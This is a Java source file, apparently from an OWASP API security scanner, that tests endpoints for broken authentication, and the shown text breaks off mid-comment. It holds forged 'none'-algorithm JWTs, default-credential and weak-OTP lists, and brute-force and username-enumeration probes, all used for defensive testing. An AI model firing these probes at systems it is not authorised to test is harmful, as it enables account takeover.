package org.owasp.astf.testcases;

import java.io.IOException;
import java.math.BigInteger;
import java.nio.charset.StandardCharsets;
import java.security.KeyFactory;
import java.security.PublicKey;
import java.security.spec.RSAPublicKeySpec;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.UUID;
import javax.crypto.Mac;
import javax.crypto.spec.SecretKeySpec;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;
import org.owasp.astf.core.EndpointInfo;
import org.owasp.astf.core.http.HttpClient;
import org.owasp.astf.core.http.HttpResponse;
import org.owasp.astf.core.http.SoftNotFoundDetector;
import org.owasp.astf.core.result.EvidenceMasking;
import org.owasp.astf.core.result.Finding;
import org.owasp.astf.core.result.Severity;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;

/**
 * Tests for API2:2023 Broken Authentication.
 *
 * <p>Covers weak credentials, JWT algorithm attacks (none / expired tokens /
 * corrupted signature), session-cookie security flags, and 2FA/MFA bypass attempts.</p>
 *
 * @see <a href="https://owasp.org/API-Security/editions/2023/en/0xa2-broken-authentication/">OWASP API2:2023</a>
 */
public class BrokenAuthenticationTestCase implements TestCase {
    private static final Logger logger = LogManager.getLogger(BrokenAuthenticationTestCase.class);
    private final ObjectMapper objectMapper = new ObjectMapper();

    // Base64url encoding of {"alg":"none","typ":"JWT"} — the forged header shared by every
    // none-algorithm JWT below, real-claims or placeholder.
    private static final String NONE_ALG_HEADER = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0";

    // JWT with "none" algorithm - known attack payload. Placeholder identity ("sub":"1234567890")
    // always tried alongside the real-claims candidate when one is available (see
    // buildNoneAlgJwtCandidates) — an identity-aware backend that keys sessions by a real subject
    // (email, username, ...) won't resolve this to any account, so the signature-bypass can be
    // structurally correct while still not authenticating as anyone. Kept in the candidate list
    // regardless, since a different backend (demo/seed account matching this exact placeholder,
    // or one that doesn't key sessions by subject at all) can still bypass on it.
    private static final String NONE_ALG_JWT =
            NONE_ALG_HEADER +
            ".eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFkbWluIiwiaWF0IjoxNTE2MjM5MDIyfQ" + // {"sub":"1234567890","name":"Admin","iat":1516239022}
            ".";  // empty signature

    // JWT with "none" algorithm and an already-expired exp claim (2001-09-08)
    private static final String EXPIRED_JWT =
            "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0" +  // {"alg":"none","typ":"JWT"}
            ".eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkFkbWluIiwiZXhwIjoxMDAwMDAwMDAwfQ" + // {"sub":"...","name":"Admin","exp":1000000000}
            ".";  // empty signature

    // Commonly-guessed OTP codes used in 2FA bypass attempts
    private static final List<String> WEAK_OTP_CODES = List.of(
            "000000", "123456", "111111", "999999", "654321", "112233"
    );

    // Some APIs return HTTP 200 on both success AND failure, carrying the real result only in
    // the response body (e.g. VAmPI: {"status":"fail","message":"..."} with a 200 status).
    // A 2xx status code alone is therefore not sufficient evidence of a successful auth bypass —
    // it must also be checked against these common failure markers in the body.
    // Common account names tried for the enumeration check — a heuristic, not exhaustive: this
    // reliably detects the vulnerability class on any target using one of these very common
    // account names, but (like any wordlist-based technique) can't prove its absence.
    private static final List<String> COMMON_USERNAMES = List.of("admin", "test", "user", "root", "guest");

    // Phrases distinguishing an "unknown account" response from a "wrong password for a real
    // account" response — the differential signal user-enumeration checks look for.
    private static final List<String> NO_SUCH_USER_MARKERS = List.of(
            "no such user", "user not found", "username not found", "account not found",
            "user does not exist", "unknown user", "no account", "user doesn't exist"
    );

    private static final int BRUTE_FORCE_ATTEMPTS = 8;

    private static final List<String> AUTH_FAILURE_BODY_MARKERS = List.of(
            "\"status\":\"fail\"", "\"status\": \"fail\"",
            "\"success\":false", "\"success\": false",
            "\"authenticated\":false", "\"authenticated\": false",
            "incorrect", "invalid credentials", "invalid username", "invalid password",
            "authentication failed", "login failed", "unauthorized", "access denied",
            "wrong password", "not correct", "does not match"
    );

    @Override
    public String getId() {
        return "ASTF-API2-2023";
    }

    @Override
    public String getName() {
        return "Broken Authentication";
    }

    @Override
    public String getDescription() {
        return """
               Tests for authentication weaknesses such as weak passwords, improper \
               token validation, missing or inconsistent authentication checks, \
               insecure session cookies, 2FA bypass, and credential exposure in URLs.
               """;
    }

    @Override
    public List<Finding> execute(EndpointInfo endpoint, HttpClient httpClient) throws IOException {
        logger.info("Executing {} test on {}", getId(), endpoint);
        List<Finding> findings = new ArrayList<>();

        // Always check for credential leakage in URLs (applies to all endpoint types)
        findings.addAll(checkTokenInUrl(endpoint));

        // Whole-word classification keeps /api/tokens or /api/authors from being taken for a
        // login endpoint, but 2.0.2 classified by substring. Where the two disagree the path
        // gets both the login/2FA checks and the generic checks, so no path gets fewer checks
        // than it did in 2.0.2.
        PathKeywordMatcher.Classification kind = PathKeywordMatcher.classify(endpoint.getPath());
        boolean isAuth = kind.runAuthChecks();
        boolean is2FA  = kind.runTwoFactorChecks();

        // Session-cookie checks apply to auth and 2FA endpoints (they set cookies on success)
        if (isAuth || is2FA) {
            findings.addAll(testSessionCookieSecurity(endpoint, httpClient));
        }

        if (isAuth) {
            findings.addAll(testWeakAuthentication(endpoint, httpClient));
            findings.addAll(testUserEnumeration(endpoint, httpClient));
            findings.addAll(testBruteForceLockout(endpoint, httpClient));
            findings.addAll(testTwoFactorBypass(endpoint, httpClient));
        } else if (is2FA) {
            findings.addAll(testTwoFactorBypass(endpoint, httpClient));
        }
        if (kind.runGenericChecks()) {
            findings.addAll(testMissingAuthentication(endpoint, httpClient));
            findings.addAll(testJwtNoneAlgorithm(endpoint, httpClient));
            findings.addAll(testJwtCorruptedSignature(endpoint, httpClient));
            findings.addAll(testJwtAnalysis(endpoint, httpClient));
        }

        return findings;
    }

    /**
     * A 2xx status code alone does not prove an authentication attempt succeeded — some APIs
     * (e.g. VAmPI) return HTTP 200 for both successful and failed logins, with the real outcome
     * only in the response body. This checks the status code AND scans the body for common
     * failure markers before treating the response as a genuine success.
     */
    private boolean looksLikeAuthSuccess(HttpResponse response) {
        if (response == null || !response.isSuccess()) {
            return false;
        }
        String body = response.getBody();
        if (body == null || body.isBlank()) {
            return true; // no body to contradict the status code
        }
        String lower = body.toLowerCase();
        return AUTH_FAILURE_BODY_MARKERS.stream().noneMatch(lower::contains);
    }

    private List<Finding> testWeakAuthentication(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();

        if (!endpoint.getMethod().equalsIgnoreCase("POST")) {
            return findings;
        }

        // Common weak credentials to test
        List<Map<String, String>> weakCredentials = List.of(
                Map.of("username", "admin", "password", "admin"),
                Map.of("username", "admin", "password", "password"),
                Map.of("username", "admin", "password", "admin123"),
                Map.of("username", "test", "password", "test"),
                Map.of("username", "user", "password", "password")
        );

        String fullUrl = endpoint.getFullUrl();
        for (Map<String, String> creds : weakCredentials) {
            try {
                String body = String.format("{\"username\":\"%s\",\"password\":\"%s\"}",
                        creds.get("username"), creds.get("password"));
                HttpResponse response = httpClient.postWithStatus(fullUrl, Map.of(), "application/json", body);

                if (looksLikeAuthSuccess(response)) {
                    Finding finding = new Finding(
                            UUID.randomUUID().toString(),
                            "Weak Default Credentials Accepted",
                            String.format("The authentication endpoint accepted weak credentials: %s/%s",
                                    creds.get("username"), creds.get("password")),
                            Severity.CRITICAL,
                            getId(),
                            endpoint.getMethod() + " " + endpoint.getPath(),
                            "Enforce strong password policies, remove default credentials, and implement account lockout after failed attempts."
                    );
                    finding.setRequestDetails("POST " + fullUrl + " with credentials: " + creds.get("username"));
                    finding.setResponseDetails("Status: " + response.getStatusCode());
                    findings.add(finding);
                    break; // One finding is enough
                }
            } catch (Exception e) {
                logger.debug("Error testing weak credentials on {}: {}", endpoint, e.getMessage());
            }
        }

        // Check for missing account lockout (no rate limiting or lockout after multiple attempts)
        if (findings.isEmpty()) {
            findings.add(new Finding(
                    UUID.randomUUID().toString(),
                    "Authentication Endpoint Requires Manual Review",
                    "Authentication endpoints should be carefully reviewed for weak credentials, " +
                    "account lockout mechanisms, rate limiting, and proper token validation.",
                    Severity.MEDIUM,
                    getId(),
                    endpoint.getMethod() + " " + endpoint.getPath(),
                    "Implement strong password policies, account lockout after failed attempts, " +
                    "rate limiting, and proper token generation using industry-standard algorithms."
            ));
        }

        return findings;
    }

    /**
     * Tests for username enumeration: compares the login response for a definitely-nonexistent,
     * randomly-generated username against a set of very common account names ({@link
     * #COMMON_USERNAMES}), both with the same wrong password. A meaningfully different response
     * (different status code, or a body that mentions "no such user" for one but not the other)
     * indicates the API distinguishes "unknown account" from "wrong password for a real account,"
     * letting an attacker enumerate valid usernames before brute-forcing them.
     * <p>
     * This is a heuristic, not an exhaustive check: it can only detect the vulnerability if one
     * of the common names happens to be a real account. A negative result doesn't prove the
     * target is safe, only that none of these particular names revealed a difference — the same
     * limitation any wordlist-based technique has.
     */
    List<Finding> testUserEnumeration(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();
        if (!endpoint.getMethod().equalsIgnoreCase("POST")) {
            return findings;
        }

        // An outside attacker has no credentials, so the attempts are sent without any first.
        // If that shows nothing and the scan has credentials (for example a gateway that wants an
        // API key even for login), the attempts are repeated with them, and a difference seen
        // only then is reported as reachable with the configured credentials at a lower severity.
        findings.addAll(testUserEnumeration(endpoint, httpClient, true));
        if (findings.isEmpty() && httpClient.hasConfiguredCredentials()) {
            findings.addAll(testUserEnumeration(endpoint, httpClient, false));
        }
        return findings;
    }

    private List<Finding> testUserEnumeration(EndpointInfo endpoint, HttpClient httpClient, boolean anonymous) {
        List<Finding> findings = new ArrayList<>();
        String fullUrl = endpoint.getFullUrl();
        String randomUsername = "nonexistent_" + UUID.randomUUID().toString().substring(0, 8);

        try {
            HttpResponse randomResponse = postLogin(httpClient, fullUrl, anonymous,
                    String.format("{\"username\":\"%s\",\"password\":\"WrongPass!23\"}", randomUsername));
            if (randomResponse == null) {
                return findings;
            }

            for (String commonUsername : COMMON_USERNAMES) {
                HttpResponse commonResponse = postLogin(httpClient, fullUrl, anonymous,
                        String.format("{\"username\":\"%s\",\"password\":\"WrongPass!23\"}", commonUsername));
                if (commonResponse == null) {
                    continue;
                }

                if (responsesRevealEnumeration(randomResponse, commonResponse)) {
                    Finding finding = new Finding(
                            UUID.randomUUID().toString(),
                            anonymous ? "User Enumeration via Differential Login Response"
                                    : "User Enumeration via Differential Login Response"
                                            + AnonymousFirstProbe.CREDENTIALED_SUFFIX,
                            String.format("The login endpoint responds differently to a definitely-nonexistent " +
                                    "username ('%s') than to the common account name '%s', both with an " +
                                    "incorrect password%s. This lets an attacker enumerate valid usernames " +
                                    "before attempting to brute-force their passwords.",
                                    randomUsername, commonUsername,
                                    anonymous ? "" : ", when the requests carry the scan's configured credentials " +
                                            "(without them, both were answered the same way)"),
                            anonymous ? Severity.MEDIUM : Severity.LOW,
                            getId(),
                            endpoint.getMethod() + " " + endpoint.getPath(),
                            "Return an identical, generic response (same status code and message, e.g. " +
                            "\"Invalid username or password\") regardless of whether the account exists."
                    );
                    finding.setEvidence(String.format(
                            "Random username '%s' -> HTTP %d%nCommon username '%s' -> HTTP %d%nRequests sent %s",
                            randomUsername, randomResponse.getStatusCode(),
                            commonUsername, commonResponse.getStatusCode(),
                            anonymous ? "without credentials" : "with the configured credentials"));
                    findings.add(finding);
                    return findings; // one confirmed instance is enough
                }
            }
        } catch (Exception e) {
            logger.debug("Error testing user enumeration on {}: {}", endpoint, e.getMessage());
        }

        return findings;
    }

    private HttpResponse postLogin(HttpClient httpClient, String url, boolean anonymous, String body) throws IOException {
        return anonymous
                ? httpClient.postWithStatusNoAuth(url, "application/json", body)
                : httpClient.postWithStatus(url, Map.of(), "application/json", body);
    }

    private boolean responsesRevealEnumeration(HttpResponse a, HttpResponse b) {
        if (a.getStatusCode() != b.getStatusCode()) {
            return true;
        }
        String bodyA = a.getBody() != null ? a.getBody().toLowerCase() : "";
        String bodyB = b.getBody() != null ? b.getBody().toLowerCase() : "";
        boolean aSaysNoSuchUser = NO_SUCH_USER_MARKERS.stream().anyMatch(bodyA::contains);
        boolean bSaysNoSuchUser = NO_SUCH_USER_MARKERS.stream().anyMatch(bodyB::contains);
        return aSaysNoSuchUser != bSaysNoSuchUser;
    }

    /**
     * Tests for missing account lockout / rate limiting: sends {@link #BRUTE_FORCE_ATTEMPTS}
     * consecutive failed login attempts against the same (common) account and confirms the API
     * never responds with a rate-limit or lockout signal (HTTP 429, or 423 Locked). No lockout
     * after repeated failures means credential-stuffing and brute-force attacks face no
     * automated resistance.
     * <p>
     * An outside attacker has no credentials, so the attempts are first sent without any. A run
     * whose every attempt is answered 401/403 exactly as a path that does not exist is answered
     * (for example by a gateway that rejects every anonymous call) never reached the login
     * handler, so it says nothing about lockout. In that case, when the scan has credentials, the
     * attempts are repeated with them and a result is reported as reachable with the configured
     * credentials, at a lower severity; without credentials nothing is reported about lockout.
     * The evidence always says which way the attempts were sent.
     */
    List<Finding> testBruteForceLockout(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();
        if (!endpoint.getMethod().equalsIgnoreCase("POST")) {
            return findings;
        }

        String fullUrl = endpoint.getFullUrl();
        try {
            LockoutRun anonymousRun = runLockoutAttempts(httpClient, fullUrl, true);
            if (anonymousRun == null || anonymousRun.lockoutSeen()) {
                return findings;
            }
            // A gateway can answer every unauthenticated request with the same 404 to hide its routes
            // while forwarding authenticated ones to a real login, so an anonymous "not served" is
            // retried with credentials like an anonymous 401/403 is. Without credentials there is
            // nothing to retry with and nothing to report.
            if (anonymousRun.pathNotServed() && !httpClient.hasConfiguredCredentials()) {
                return findings;
            }
            if (!anonymousRun.pathNotServed() && !anonymousRun.rejectedBeforeHandler()) {
                findings.add(lockoutFinding(endpoint, anonymousRun, true, null));
                return findings;
            }
            if (!anonymousRun.pathNotServed() && !httpClient.hasConfiguredCredentials()) {
                // 2.0.2 reported missing lockout here. It may only be a global authentication filter
                // answering before the login handler, which cannot be told apart without credentials, so
                // keep the finding at LOW and say so, instead of staying silent.
                logger.info("Lockout check on {}: every attempt sent without credentials got HTTP {}, the same " +
                        "answer as a path that does not exist; no credentials are configured to retry with, " +
                        "so the finding is reported at LOW with that doubt stated.",
                        fullUrl, anonymousRun.lastResponse().getStatusCode());
                findings.add(lockoutDoubtFinding(endpoint, anonymousRun, false));
                return findings;
            }

            LockoutRun credentialedRun = runLockoutAttempts(httpClient, fullUrl, false);
            if (credentialedRun == null || credentialedRun.lockoutSeen() || credentialedRun.pathNotServed()) {
                return findings;
            }
            if (credentialedRun.rejectedBeforeHandler()) {
                logger.info("Lockout check on {}: attempts were rejected like an unknown path both without " +
                        "credentials and with the configured credentials (HTTP {}); reporting at LOW with " +
                        "that doubt stated.", fullUrl, credentialedRun.lastResponse().getStatusCode());
                findings.add(lockoutDoubtFinding(endpoint, credentialedRun, true));
                return findings;
            }
            findings.add(lockoutFinding(endpoint, credentialedRun, false, anonymousRun));
        } catch (Exception e) {
            logger.debug("Error testing brute-force lockout on {}: {}", endpoint, e.getMessage());
        }

        return findings;
    }

    /**
     * One run of failed login attempts.
     *
     * @param lastResponse          the last response received
     * @param lockoutSeen           true if an attempt was answered 429 or 423
     * @param rejectedBeforeHandler true if every attempt was answered 401/403 the same way as a
     *                              request to a path that does not exist, sent the same way
     * @param pathNotServed         true if every attempt was answered 404 exactly as a made-up sibling
     *                              path is, so no login handler exists here and lockout cannot be judged
     */
    private record LockoutRun(HttpResponse lastResponse, boolean lockoutSeen, boolean rejectedBeforeHandler,
                              boolean pathNotServed) { }

    /** @return the run, or {@code null} if an attempt got no response at all */
    private LockoutRun runLockoutAttempts(HttpClient httpClient, String fullUrl, boolean anonymous)
            throws IOException {
        HttpResponse lastResponse = null;
        boolean allRejected = true;
        boolean allNotFound = true;
        for (int attempt = 0; attempt < BRUTE_FORCE_ATTEMPTS; attempt++) {
            lastResponse = postLogin(httpClient, fullUrl, anonymous,
                    String.format("{\"username\":\"admin\",\"password\":\"WrongPass-%d!\"}", attempt));
            if (lastResponse == null) {
                return null;
            }
            if (lastResponse.isRateLimited() || lastResponse.getStatusCode() == 423) {
                return new LockoutRun(lastResponse, true, false, false);
            }
            int status = lastResponse.getStatusCode();
            allRejected &= status == 401 || status == 403;
            allNotFound &= status == 404;
        }
        boolean rejectedBeforeHandler = allRejected
                && answeredLikeUnknownPath(httpClient, fullUrl, anonymous, lastResponse);
        // A real login handler can also answer 404 ("user not found"), so a 404 only means "no handler
        // here" when a made-up sibling path gets the identical answer. Comparing status and body is
        // what keeps that real case reported (issues #144, #165).
        boolean pathNotServed = allNotFound
                && answeredLikeUnknownPath(httpClient, fullUrl, anonymous, lastResponse);
        return new LockoutRun(lastResponse, false, rejectedBeforeHandler, pathNotServed);
    }

    /**
     * Sends the same kind of login attempt to a sibling path that does not exist. If that is
     * answered with the same status and body as the login attempts, the 401/403 came from
     * something in front of the handler (a gateway or global auth filter), not from the login
     * handler rejecting a wrong password. If the sibling request fails, this answers
     * {@code false}, so the check keeps reporting as it did before.
     */
    private boolean answeredLikeUnknownPath(HttpClient httpClient, String fullUrl, boolean anonymous,
                                            HttpResponse loginResponse) {
        okhttp3.HttpUrl url = okhttp3.HttpUrl.parse(fullUrl);
        if (url == null) {
            return false;
        }
        okhttp3.HttpUrl sibling = url.resolve("astf-lockout-check-" + UUID.randomUUID().toString().substring(0, 8));
        if (sibling == null) {
            return false;
        }
        try {
            HttpResponse unknown = postLogin(httpClient, sibling.toString(), anonymous,
                    "{\"username\":\"admin\",\"password\":\"WrongPass-0!\"}");
            return unknown != null
                    && unknown.getStatusCode() == loginResponse.getStatusCode()
                    && SoftNotFoundDetector.normalizeBody(unknown.getBody())
                            .equals(SoftNotFoundDetector.normalizeBody(loginResponse.getBody()));
        } catch (IOException e) {
            logger.debug("Unknown-path comparison for the lockout check failed on {}: {}", fullUrl, e.getMessage());
            return false;
        }
    }

    /**
     * The lockout finding for a run that never showed a 429/423 but whose attempts were all answered
     * like a path that does not exist, so they may not have reached the login handler at all.
     */
    private Finding lockoutDoubtFinding(EndpointInfo endpoint, LockoutRun run, boolean withCredentials) {
        Finding finding = new Finding(
                UUID.randomUUID().toString(),
                "No Account Lockout or Rate Limiting on Repeated Failed Logins (not confirmed)",
                String.format("%d consecutive failed login attempts produced no rate-limiting or lockout " +
                        "response (HTTP 429/423), but every one was answered with HTTP %d, the same answer as a " +
                        "path that does not exist, so they may have been rejected by a gateway or a global " +
                        "authentication filter before reaching the login handler. If the login handler was " +
                        "reached, this allows unrestricted brute-force and credential-stuffing attacks.",
                        BRUTE_FORCE_ATTEMPTS, run.lastResponse().getStatusCode()),
                Severity.LOW,
                getId(),
                endpoint.getMethod() + " " + endpoint.getPath(),
                "Verify with an attempt that reaches the login handler, and implement account lockout or " +
                "exponential rate limiting after a small number of failed attempts (e.g. 5)."
        );
        finding.setEvidence("Last of " + BRUTE_FORCE_ATTEMPTS + " attempts returned HTTP " +
                run.lastResponse().getStatusCode() + " with no lockout signal. Attempts sent " +
                (withCredentials ? "with the configured credentials" : "without credentials, and no credentials are configured to retry with"));
        return finding;
    }

    private Finding lockoutFinding(EndpointInfo endpoint, LockoutRun run, boolean anonymous, LockoutRun anonymousRun) {
        Finding finding = new Finding(
                UUID.randomUUID().toString(),
                anonymous ? "No Account Lockout or Rate Limiting on Repeated Failed Logins"
                        : "No Account Lockout or Rate Limiting on Repeated Failed Logins"
                                + AnonymousFirstProbe.CREDENTIALED_SUFFIX,
                String.format("%d consecutive failed login attempts against the same account produced " +
                        "no rate-limiting or lockout response (HTTP 429/423)%s. This allows unrestricted " +
                        "brute-force and credential-stuffing attacks against user accounts%s.",
                        BRUTE_FORCE_ATTEMPTS,
                        anonymous ? "" : " when the attempts carry the scan's configured credentials " +
                                "(without them, every attempt was rejected before reaching the login handler)",
                        anonymous ? "" : " by anyone holding such credentials"),
                anonymous ? Severity.MEDIUM : Severity.LOW,
                getId(),
                endpoint.getMethod() + " " + endpoint.getPath(),
                "Implement account lockout or exponential rate limiting after a small number of failed " +
                "attempts (e.g. 5), and consider CAPTCHA or IP-based throttling for repeated failures."
        );
        String evidence = "Last of " + BRUTE_FORCE_ATTEMPTS + " attempts returned HTTP " +
                run.lastResponse().getStatusCode() + " with no lockout signal. Attempts sent " +
                (anonymous ? "without credentials" : "with the configured credentials");
        if (anonymousRun != null) {
            evidence += ". Sent without credentials, every attempt got HTTP " +
                    anonymousRun.lastResponse().getStatusCode() +
                    ", the same answer as a path that does not exist";
        }
        finding.setEvidence(evidence);
        return finding;
    }

    private List<Finding> testMissingAuthentication(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();

        if (!endpoint.isRequiresAuthentication()) {
            return findings;
        }

        try {
            String fullUrl = endpoint.getFullUrl();
            HttpResponse response = null;

            // Send request without any authentication headers — using the *NoAuth variants is
            // required here, not just an empty headers map: HttpClient always attaches the
            // configured bearer token/API key as a default header regardless of what's passed as
            // additional headers, so a plain Map.of() would silently still be authenticated.
            switch (endpoint.getMethod().toUpperCase()) {
                case "GET"    -> response = httpClient.getWithStatusNoAuth(fullUrl);
                case "POST"   -> response = httpClient.postWithStatusNoAuth(fullUrl, "application/json", "{}");
                case "PUT"    -> response = httpClient.putWithStatusNoAuth(fullUrl, "application/json", "{}");
                case "DELETE" -> response = httpClient.deleteWithStatusNoAuth(fullUrl);
                default -> {
                    // Fall back to string-based check for unsupported methods
                    String body = httpClient.getNoAuth(fullUrl);
                    if (body == null || body.isEmpty()) {
                        // Strict request got nothing: try the 2.0.2 form with custom headers kept
                        body = httpClient.getCustomHeaderNamesKeptBy202NoAuth().isEmpty()
                                ? body : httpClient.getNoAuthKeepingCustomHeaders(fullUrl);
                    }
                    if (body != null && !body.isEmpty()
                            && !body.contains("unauthorized")
                            && !body.contains("authentication")) {
                        findings.add(buildMissingAuthFinding(endpoint));
                    }
                    return findings;
                }
            }

            if (looksLikeAuthSuccess(response)) {
                // A 2xx response without auth headers indicates missing authentication controls
                findings.add(buildMissingAuthFinding(endpoint));
            } else {
                // The strict request above leaves every custom header off. An API gateway that wants
                // its own key in a custom header (for example Ocp-Apim-Subscription-Key) rejects that
                // request before it reaches the API, so also send it as 2.0.2 did, with the custom
                // headers kept, and report what that shows, saying so in the evidence.
                List<String> keptHeaders = httpClient.getCustomHeaderNamesKeptBy202NoAuth();
                if (!keptHeaders.isEmpty()) {
                    String method = endpoint.getMethod().toUpperCase();
                    HttpResponse withHeaders = httpClient.sendWithStatusNoAuthKeepingCustomHeaders(
                            method, fullUrl, "application/json", "{}");
                    if (looksLikeAuthSuccess(withHeaders)) {
                        Finding finding = buildMissingAuthFinding(endpoint);
                        finding.setEvidence("Rejected without any custom header (HTTP "
                                + (response != null ? response.getStatusCode() : "no response")
                                + "), but accepted (HTTP " + withHeaders.getStatusCode() + ") with no Authorization, "
                                + "API key or cookie and with these configured custom headers kept: "
                                + String.join(", ", keptHeaders)
                                + ". If one of them is the gateway's own key this is expected; if they identify the "
                                + "user, the endpoint is not checking the Authorization header.");
                        findings.add(finding);
                    }
                }
            }
        } catch (Exception e) {
            logger.debug("Error testing missing authentication on {}: {}", endpoint, e.getMessage());
        }

        return findings;
    }

    private Finding buildMissingAuthFinding(EndpointInfo endpoint) {
        return new Finding(
                UUID.randomUUID().toString(),
                "Missing Authentication Controls",
                "The API endpoint appears to be accessible without proper authentication.",
                Severity.HIGH,
                getId(),
                endpoint.getMethod() + " " + endpoint.getPath(),
                "Implement consistent authentication checks across all API endpoints that require them."
        );
    }

    /**
     * Builds every forged "none"-algorithm JWT candidate worth trying, real-claims first then
     * the placeholder — additive, not a choice between them. Confirmed live against crAPI: its
     * identity service keys sessions by the real {@code sub} (the user's email), so the
     * hardcoded placeholder ({@code "sub":"1234567890"}) never resolves to any account there —
     * the signature-bypass is structurally correct but the response still isn't a success. But a
     * different target could be the other way around (a demo/seed account matching the
     * placeholder subject, or no subject-based session keying at all), so both candidates are
     * always tried when a real token is configured; only the placeholder is tried otherwise.
     */
    private List<String> buildNoneAlgJwtCandidates(HttpClient httpClient) {
        List<String> candidates = new ArrayList<>();
        String realToken = httpClient.getConfiguredBearerToken();
        if (realToken != null && !realToken.isBlank()) {
            String[] parts = realToken.split("\\.");
            if (parts.length >= 2) {
                candidates.add(NONE_ALG_HEADER + "." + parts[1] + ".");
            }
        }
        candidates.add(NONE_ALG_JWT);
        return candidates;
    }

    private List<Finding> testJwtNoneAlgorithm(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();

        if (!endpoint.isRequiresAuthentication()) {
            return findings;
        }

        try {
            String fullUrl = endpoint.getFullUrl();

            // Step 1 — baseline probe: send the request with NO auth header.
            // If the server returns 2xx without any credentials the endpoint is public;
            // a subsequent 2xx with a JWT-none token tells us nothing (it would have
            // returned 2xx anyway).  Only proceed when the baseline is 4xx/5xx.
            HttpResponse baseline = probeWithoutAuth(endpoint, httpClient, fullUrl);

            if (baseline == null || baseline.isSuccess()) {
                // Endpoint is publicly accessible — JWT-none test would be a false positive.
                logger.debug("Skipping JWT-none test for {} {} — endpoint is publicly accessible (baseline HTTP {})",
                        endpoint.getMethod(), endpoint.getPath(),
                        baseline == null ? "null" : baseline.getStatusCode());
                return findings;
            }

            // Step 2 — send the JWT-none token, once per forged-identity candidate.  A 2xx
            // response NOW means the unsigned token bypassed authentication on an endpoint that
            // normally requires it. Try every candidate rather than stopping at the first hit —
            // different backends can be vulnerable to different candidates (see
            // buildNoneAlgJwtCandidates), so all bypasses found are reported, not just one. On a
            // backend that accepts any structurally-valid none-alg token without checking claims
            // at all, both candidates will bypass — that's correctly two findings (two distinct
            // forged tokens each independently defeated signature validation), not a duplicate,
            // so the title is tagged per-candidate to make that legible in the report.
            for (String candidate : buildNoneAlgJwtCandidates(httpClient)) {
                Map<String, String> noneAlgHeaders = Map.of("Authorization", "Bearer " + candidate);
                HttpResponse response = switch (endpoint.getMethod().toUpperCase()) {
                    case "POST"   -> httpClient.postWithStatus(fullUrl, noneAlgHeaders, "application/json", "{}");
                    case "PUT"    -> httpClient.putWithStatus(fullUrl, noneAlgHeaders, "application/json", "{}");
                    case "DELETE" -> httpClient.deleteWithStatus(fullUrl, noneAlgHeaders);
                    default       -> httpClient.getWithStatus(fullUrl, noneAlgHeaders);
                };

                if (looksLikeAuthSuccess(response)) {
                    boolean isPlaceholder = candidate.equals(NONE_ALG_JWT);
                    String candidateLabel = isPlaceholder ? "placeholder token" : "real-claims token";
                    Finding finding = new Finding(
                            UUID.randomUUID().toString(),
                            "JWT 'none' Algorithm Accepted (" + candidateLabel + ")",
                            "The API accepted a JWT token with 'none' signing algorithm, which means " +
                            "tokens can be forged without a valid signature.",
                            Severity.CRITICAL,
                            getId(),
                            endpoint.getMethod() + " " + endpoint.getPath(),
                            "Always validate JWT signatures. Reject tokens with 'none' or 'null' algorithm. " +
                            "Use a whitelist of accepted signing algorithms."
                    );
                    finding.setEvidence("Server returned HTTP " + response.getStatusCode() +
                            " when presented with a JWT using 'none' algorithm (baseline without auth: HTTP " +
                            baseline.getStatusCode() + "), forged using " +
                            (isPlaceholder ? "a placeholder identity (sub=1234567890)" : "the target's own real claims"));
                    findings.add(finding);
                }
            }
        } catch (Exception e) {
            logger.debug("Error testing JWT none algorithm on {}: {}", endpoint, e.getMessage());
        }

        return findings;
    }

    /**
     * Checks whether the server accepts the configured JWT with one character of its signature
     * flipped. That is the cheapest "signature not verified" check: unlike {@code alg: none},
     * the header still names a real algorithm and a signature is present, just wrong — so
     * libraries that only block {@code none} still fall for it.
     */
    List<Finding> testJwtCorruptedSignature(EndpointInfo endpoint, HttpClient httpClient) {
        List<Finding> findings = new ArrayList<>();

        if (!endpoint.isRequiresAuthentication()) {
            return findings;
        }

        String realToken = httpClient.getConfiguredBearerToken();
        if (realToken == null || realToken.isBlank()) {
            return findings;
        }

        String corrupted = corruptJwtSignature(realToken.trim());
        if (corrupted == null) {
            // Not a three-part JWT (opaque bearer, API key, malformed). Nothing to flip.
            return findings;
        }

        try {
            String fullUrl = endpoint.getFullUrl();
            HttpResponse baseline = probeWithoutAuth(endpoint, httpClient, fullUrl);
            if (baseline == null || baseline.isSuccess()) {
                logger.debug("Skipping corrupted-signature JWT test for {} {} — endpoint is publicly accessible",
                        endpoint.getMethod(), endpoint.getPath());
                return findings;
            }

            // Always probe with GET: signature verification does not depend on the HTTP
            // method, and using the endpoint's real method would mutate or delete data when
            // the target is vulnerable (review on #196).
            Map<String, String> headers = Map.of("Authorization", "Bearer " + corrupted);
            HttpResponse response = httpClient.getWithStatus(fullUrl, headers);

            if (looksLikeAuthSuccess(response)) {
                Finding finding = new Finding(
                        UUID.randomUUID().toString(),
                        "JWT Signature Not Verified",
                        "The API accepted the configured JWT after one character of its signature was "
                                + "changed. The server is decoding the token without verifying the "
                                + "signature, so anyone can mint a token for any user by editing the payload.",
                        Severity.CRITICAL,
                        getId(),
                        endpoint.getMethod() + " " + endpoint.getPath(),
                        "Always verify JWT signatures with the issuer's key. Reject tokens whose "
                                + "signature does not validate. Do not use decode-only JWT APIs in production."
                );
                finding.setEvidence("Server returned HTTP " + response.getStatusCode()
                        + " for a token whose signature differs from the configured token by one "
                        + "character (baseline without auth: HTTP " + baseline.getStatusCode() + ").");
                findings.add(finding);
            }
        } catch (Exception e) {
            logger.debug("Error testing corrupted JWT signature on {}: {}", endpoint, e.getMessage());
        }

        return findings;
    }

    /**
     * Returns the JWT with the first character of the signature segment flipped between
     * {@code A} and {@code B} (both valid base64url), or {@code null} when {@code token} is not a
